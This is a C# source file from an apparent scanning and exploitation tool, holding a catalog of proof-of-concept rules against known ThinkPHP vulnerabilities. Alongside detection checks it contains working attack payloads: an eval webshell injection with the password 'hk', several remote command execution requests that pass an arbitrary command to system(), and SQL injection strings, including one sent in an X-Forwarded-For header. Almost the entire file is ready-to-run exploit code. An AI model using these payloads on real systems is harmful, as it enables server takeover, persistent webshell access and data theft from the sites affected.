using System.Text.RegularExpressions;
using PlutoxShell.Builtin.Native.Infrastructure;

namespace PlutoxShell.Builtin.Native.Features.Poc;

public static partial class FrameworkCatalog
{
    private const string Md5One = "c4ca4238a0b923820dcc509a6f75849b";
    private const string Md52333 = "56540676a129760a3";

    private static IEnumerable<PocRule> ThinkPhpRules()
    {
        yield return PocRules.Get("framework/thinkphp/thinkphp2_rce.py", "framework", "Thinkphp 2.x rce", "",
            "/index.php?s=a/b/c/${var_dump(md5(1))}", Md5One, attack: async execution =>
            {
                var response = await execution.GetAsync(@"/index.php?s=a/b/c/${@print(eval($_POST[hk]))}").ConfigureAwait(false);
                var outcome = PocOutcome.From(response.StatusCode == 200, response.StatusCode == 200 ? "ThinkPHP 2.x eval webshell 地址可访问，密码 hk" : "webshell 地址未返回 200", response);
                outcome.Data["webshell"] = response.Uri.ToString();
                outcome.Data["password"] = "hk";
                return outcome;
            }).Document("attack", "GET", @"/index.php?s=a/b/c/${@print(eval($_POST[hk]))}", "HTTP 200，密码 hk");
        yield return PocRules.Get("framework/thinkphp/thinkphp5022_5129.py", "framework", "Thinkphp5 5.0.22/5.1.29 Remote Code Execution Vulnerability", "",
            @"/index.php?s=/Index/\think\app/invokefunction&function=call_user_func_array&vars[0]=md5&vars[1][]=1", Md5One,
            attack: PocRules.CommandGet(@"/index.php?s=index/think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]={command}"))
            .Document("attack", "GET", "invokefunction system vars[1][]=options.command", "返回命令输出");
        yield return PocRules.Rule("framework/thinkphp/thinkphp5023_rce.py", "framework", "ThinkPHP5 5.0.23 Remote Code Execution Vulnerability", "", async execution =>
        {
            const string path = "/index.php?s=captcha";
            const string body = "_method=__construct&filter[]=phpinfo&method=get&server[REQUEST_METHOD]=1";
            var response = await execution.SendAsync("POST", path, body, FormHeaders).ConfigureAwait(false);
            var control = await execution.SendAsync("POST", path, null, FormHeaders).ConfigureAwait(false);
            var matched = response.Text.Contains("PHP Version", StringComparison.Ordinal) && !control.Text.Contains("PHP Version", StringComparison.Ordinal);
            var outcome = PocOutcome.From(matched, matched ? "captcha __construct 触发 phpinfo 且空请求无该特征" : "phpinfo 差异判定不成立", response);
            outcome.Data["payload"] = body;
            return outcome;
        }, PocRules.CommandSend("POST", "/index.php?s=captcha", "_method=__construct&filter[]=system&method=get&server[REQUEST_METHOD]={command}", FormHeaders))
            .Document("verify", "POST", "/index.php?s=captcha", "payload 响应含 PHP Version 且空 POST 不含", FormHeaders, "_method=__construct&filter[]=phpinfo&method=get&server[REQUEST_METHOD]=1")
            .Document("attack", "POST", "/index.php?s=captcha", "filter[]=system，server[REQUEST_METHOD]=options.command", FormHeaders);
        yield return PocRules.Get("framework/thinkphp/thinkphp5_sqli.py", "framework", "ThinkPHP5 SQL Injection Vulnerability && Sensitive Information Disclosure Vulnerability", "",
            "/index.php?ids[0,updatexml(0,concat(0xa,user()),0)]=1", "XPATH syntax error");
        yield return PocRules.Get("framework/thinkphp/thinkphp_driver_display_rce.py", "framework", "thinkphp_driver_display_rce", "",
            @"index.php?s=index/\think\view\driver\Php/display&content=%3C?php%20var_dump(md5(2333));?%3E", Md52333[..16]);
        yield return PocRules.Rule("framework/thinkphp/thinkphp_index_construct_rce.py", "framework", "thinkphp_index_construct_rce", "", async execution =>
        {
            const string body = "s=4e5e5d7364f443e28fbf0d3ae744a59a&_method=__construct&method&filter[]=var_dump";
            var response = await execution.SendAsync("POST", "index.php?s=index/index/index", body, FormHeaders).ConfigureAwait(false);
            var matched = response.Text.Contains("4e5e5d7364f443e28fbf0d3ae744a59a", StringComparison.Ordinal) && !response.Text.Contains("var_dump", StringComparison.Ordinal);
            return PocOutcome.From(matched, matched ? "var_dump 输出随机字符串且未回显函数字面量" : "construct/filter 成功条件不成立", response);
        }).Document("verify", "POST", "index.php?s=index/index/index", "包含随机字符串且不包含 var_dump", FormHeaders, "s=4e5e5d7364f443e28fbf0d3ae744a59a&_method=__construct&method&filter[]=var_dump");
        yield return PocRules.Rule("framework/thinkphp/thinkphp_index_showid_rce.py", "framework", "thinkphp_index_showid_rce", "", async execution =>
        {
            var trigger = await execution.GetAsync(@"index.php?s=my-show-id-\x5C..\x5CTpl\x5C8edy\x5CHome\x5Cmy_1{~var_dump(md5(2333))}]").ConfigureAwait(false);
            var logPath = @"index.php?s=my-show-id-\x5C..\x5CRuntime\x5CLogs\x5C" + DateTime.Now.ToString("yy_MM_dd") + ".log";
            var log = await execution.GetAsync(logPath).ConfigureAwait(false);
            var matched = log.Text.Contains(Md52333, StringComparison.Ordinal);
            var outcome = PocOutcome.From(matched, matched ? "模板日志被写入并在当日日志中读取到 md5" : "当日 Runtime 日志未包含 md5 结果", log);
            outcome.Data["trigger_status"] = trigger.StatusCode.ToString();
            outcome.Data["payload"] = log.Uri.ToString();
            return outcome;
        }).Document("verify", "GET", "show-id 模板写日志 + Runtime/Logs/{yy_MM_dd}.log", "日志包含 md5(2333)");
        yield return PocRules.Rule("framework/thinkphp/thinkphp_invoke_func_code_exec.py", "framework", "thinkphp_invoke_func_code_exec", "", async execution =>
        {
            var home = await execution.GetAsync().ConfigureAwait(false);
            var controllers = Regex.Matches(home.Text, "<a[\\s+]href=\"/[A-Za-z]+", RegexOptions.CultureInvariant, TimeSpan.FromSeconds(2))
                .Select(match => match.Value.Split('/')[1]).Append("index").Distinct(StringComparer.OrdinalIgnoreCase);
            NativeHttpResponse? last = null;
            foreach (var controller in controllers)
            {
                var path = $"index.php?s={controller}/\\think\\app/invokefunction&function=call_user_func_array&vars[0]=md5&vars[1][]=2333";
                last = await execution.GetAsync(path).ConfigureAwait(false);
                if (last.Text.Contains(Md52333, StringComparison.Ordinal))
                {
                    var yes = PocOutcome.Yes("控制器 invokefunction 执行 md5", last);
                    yes.Data["controller"] = controller;
                    return yes;
                }
            }
            return PocOutcome.No("发现的所有控制器均未执行 md5", last ?? home);
        }).Document("verify", "GET", "首页提取控制器 + /invokefunction", "任一控制器响应包含 md5(2333)");
        yield return PocRules.Get("framework/thinkphp/thinkphp_lite_code_exec.py", "framework", "thinkphp_lite_code_exec", "",
            "index.php/module/action/param1/$%7B@print%28md5%282333%29%29%7D", Md52333);
        yield return PocRules.Rule("framework/thinkphp/thinkphp_method_filter_code_exec.py", "framework", "thinkphp_method_filter_code_exec", "", async execution =>
        {
            var response = await execution.FormAsync("index.php", new Dictionary<string, string>
            {
                ["c"] = "var_dump", ["f"] = "4e5e5d7364f443e28fbf0d3ae744a59a", ["_method"] = "filter",
            }).ConfigureAwait(false);
            var matched = response.Text.Contains("4e5e5d7364f443e28fbf0d3ae744a59a", StringComparison.Ordinal) && !response.Text.Contains("var_dump", StringComparison.Ordinal);
            return PocOutcome.From(matched, matched ? "_method=filter 调用 var_dump 成功" : "filter 调用成功条件不成立", response);
        }).Document("verify", "POST", "index.php", "包含随机字符串且不包含 var_dump", FormHeaders, "c=var_dump&f=4e5e5d7364f443e28fbf0d3ae744a59a&_method=filter");
        yield return PocRules.FirstGet("framework/thinkphp/thinkphp_multi_sql_leak.py", "framework", "thinkphp_multi_sql_leak", "", new[]
        {
            "index.php?s=/home/shopcart/getPricetotal/tag/1%27", "index.php?s=/home/shopcart/getpriceNum/id/1%27",
            "index.php?s=/home/user/cut/id/1%27", "index.php?s=/home/service/index/id/1%27", "index.php?s=/home/pay/chongzhi/orderid/1%27",
            "index.php?s=/home/order/complete/id/1%27", "index.php?s=/home/order/detail/id/1%27", "index.php?s=/home/order/cancel/id/1%27",
        }, "SQL syntax");
        yield return PocRules.Get("framework/thinkphp/thinkphp_pay_orderid_sqli.py", "framework", "thinkphp_pay_orderid_sqli", "",
            "index.php?s=/home/pay/index/orderid/1%27)UnIoN/**/All/**/SeLeCT/**/Md5(2333)--+", Md52333[..16]);
        yield return PocRules.Rule("framework/thinkphp/thinkphp_request_input_rce.py", "framework", "thinkphp_request_input_rce", "", async execution =>
        {
            var response = await execution.GetAsync(@"index.php?s=index/\think\Request/input&filter=phpinfo&data=1").ConfigureAwait(false);
            var home = await execution.GetAsync().ConfigureAwait(false);
            var matched = response.Text.Contains("PHP Version", StringComparison.Ordinal) && !home.Text.Contains("PHP Version", StringComparison.Ordinal);
            return PocOutcome.From(matched, matched ? "Request/input 调用 phpinfo 且首页无此特征" : "phpinfo 差异判定不成立", response);
        }).Document("verify", "GET", @"index.php?s=index/\think\Request/input&filter=phpinfo&data=1", "响应含 PHP Version 且首页不含");
        yield return PocRules.Get("framework/thinkphp/thinkphp_view_recent_xff_sqli.py", "framework", "thinkphp_view_recent_xff_sqli", "",
            "index.php?s=/home/article/view_recent/name/1", Md52333[..16], headers: PocRules.Headers("X-Forwarded-For", "1')And/**/ExtractValue(1,ConCat(0x5c,(sElEct/**/Md5(2333))))#"));
    }
}
